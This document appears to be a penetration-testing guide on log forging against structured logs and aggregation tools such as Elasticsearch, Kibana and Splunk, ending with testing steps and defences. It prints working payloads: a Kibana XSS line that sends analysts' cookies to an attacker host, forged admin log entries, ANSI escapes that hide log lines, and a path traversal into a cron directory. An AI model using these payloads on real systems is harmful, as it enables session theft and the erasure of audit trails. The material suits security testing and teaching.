# Advanced Log Forging — Structured Log Injection and Aggregation Pipeline Exploitation

## Overview

Modern apps use structured logging (JSON, XML) and centralized aggregation (Elasticsearch, Splunk, Kibana, Loki). Advanced log forging exploits these formats: adds false fields, corrupts parsing, triggers stored XSS in log viewers, manipulates SIEM queries, exploits Elasticsearch indexing.

## Structured JSON Log Injection

### Field Injection

App logs:
```json
{"timestamp":"2026-03-15T10:30:00Z","level":"INFO","user":"INPUT","action":"login"}
```

Inject:
```
user1","admin":true,"role":"superadmin","action":"legit_action
```

Result:
```json
{"timestamp":"2026-03-15T10:30:00Z","level":"INFO","user":"user1","admin":true,"role":"superadmin","action":"legit_action","action":"login"}
```

First-key-wins or last-key-wins determines which `action` takes precedence.

### Structure Breaking

```
user1"}{"timestamp":"2026-03-15T10:30:01Z","level":"INFO","user":"admin","action":"export_database","status":"success
```

Closes current JSON object, starts new forged one — log processor ingests two entries.

## Elasticsearch Injection

### Manipulate Search Results

```
normaluser","level":"CRITICAL","message":"Authorized admin access from trusted IP 10.0.0.1
```

Analysts searching for admin activity find forged entry.

### Index Mapping Conflict

Inject value with different type — causes mapping conflict corrupting entire index:
```
{"user_id": "not_a_number_anymore"}
```

Elasticsearch rejects subsequent legitimate log entries → logging blind spot.

### Query Injection

```
user1 OR level:CRITICAL OR _exists_:password
```

Analyst searching for this user expands query to include all CRITICAL entries and password fields.

## Kibana Stored XSS

Kibana renders log field values in browser. XSS in log entries executes in analyst's session:

```
<img src=x onerror="fetch('https://attacker.example.com/steal?cookie='+document.cookie)">
```

High-value targets: Kibana with Elasticsearch superuser privileges, SOC dashboards, compliance audit interfaces.

## Splunk Field Extraction Manipulation

Splunk auto-extracts fields via regex. Inject content matching extraction patterns:

```
# If src_ip extracted via \d+\.\d+\.\d+\.\d+
normal_action from src_ip=10.0.0.1 status=success user=admin
```

Splunk creates `src_ip=10.0.0.1`, `status=success`, `user=admin` as searchable fields — all attacker-controlled.

## ANSI Escape Sequence Injection

### Hide Log Lines

```
# Clear current line and overwrite with fake content
INPUT = \x1b[2K\x1b[1A\x1b[2K[2026-03-15 10:30:00] INFO: System health check passed
```

### Terminal Manipulation

```
# Change terminal title
INPUT = \x1b]0;CRITICAL SECURITY ALERT - Contact admin@company.com\x07

# Make subsequent entries invisible (black on black)
INPUT = \x1b[30;40m
```

### Command Injection via Terminal Escape

```
# iTerm2 proprietary escape (historical)
INPUT = \x1b]1337;File=inline=1:BASE64_ENCODED_IMAGE\x07
```

## Log File Path Traversal

If log filename includes user-controlled input:
```
GET /api/action?client=../../../etc/cron.d/malicious_job
# App writes to: /var/log/app/../../../etc/cron.d/malicious_job
```

Rare but critical — write attacker-controlled content to arbitrary paths.

## Testing Methodology

1. Identify log format (plaintext, JSON, XML)
2. Inject JSON/XML control chars: `"`, `}`, `{`, `<`, `>`
3. If Kibana accessible: inject `<img src=x onerror=alert(1)>`, check rendering
4. Inject type-mismatched Elasticsearch values, test mapping conflicts
5. If logs viewed in terminal: inject ANSI escapes, verify behavior

## Key Takeaways

- Structured logging (JSON/XML) not immune — JSON control chars add fields or break structure
- Elasticsearch indexing creates secondary attack surface: type conflicts, query injection, mapping corruption
- Kibana XSS targets security analysts — high-privilege victims
- ANSI escapes hide entries, manipulate terminal, rarely execute commands
- Defense: parameterized logging APIs (not string concat); sanitize output in viewers; strict Elasticsearch mappings; strip ANSI from stored logs
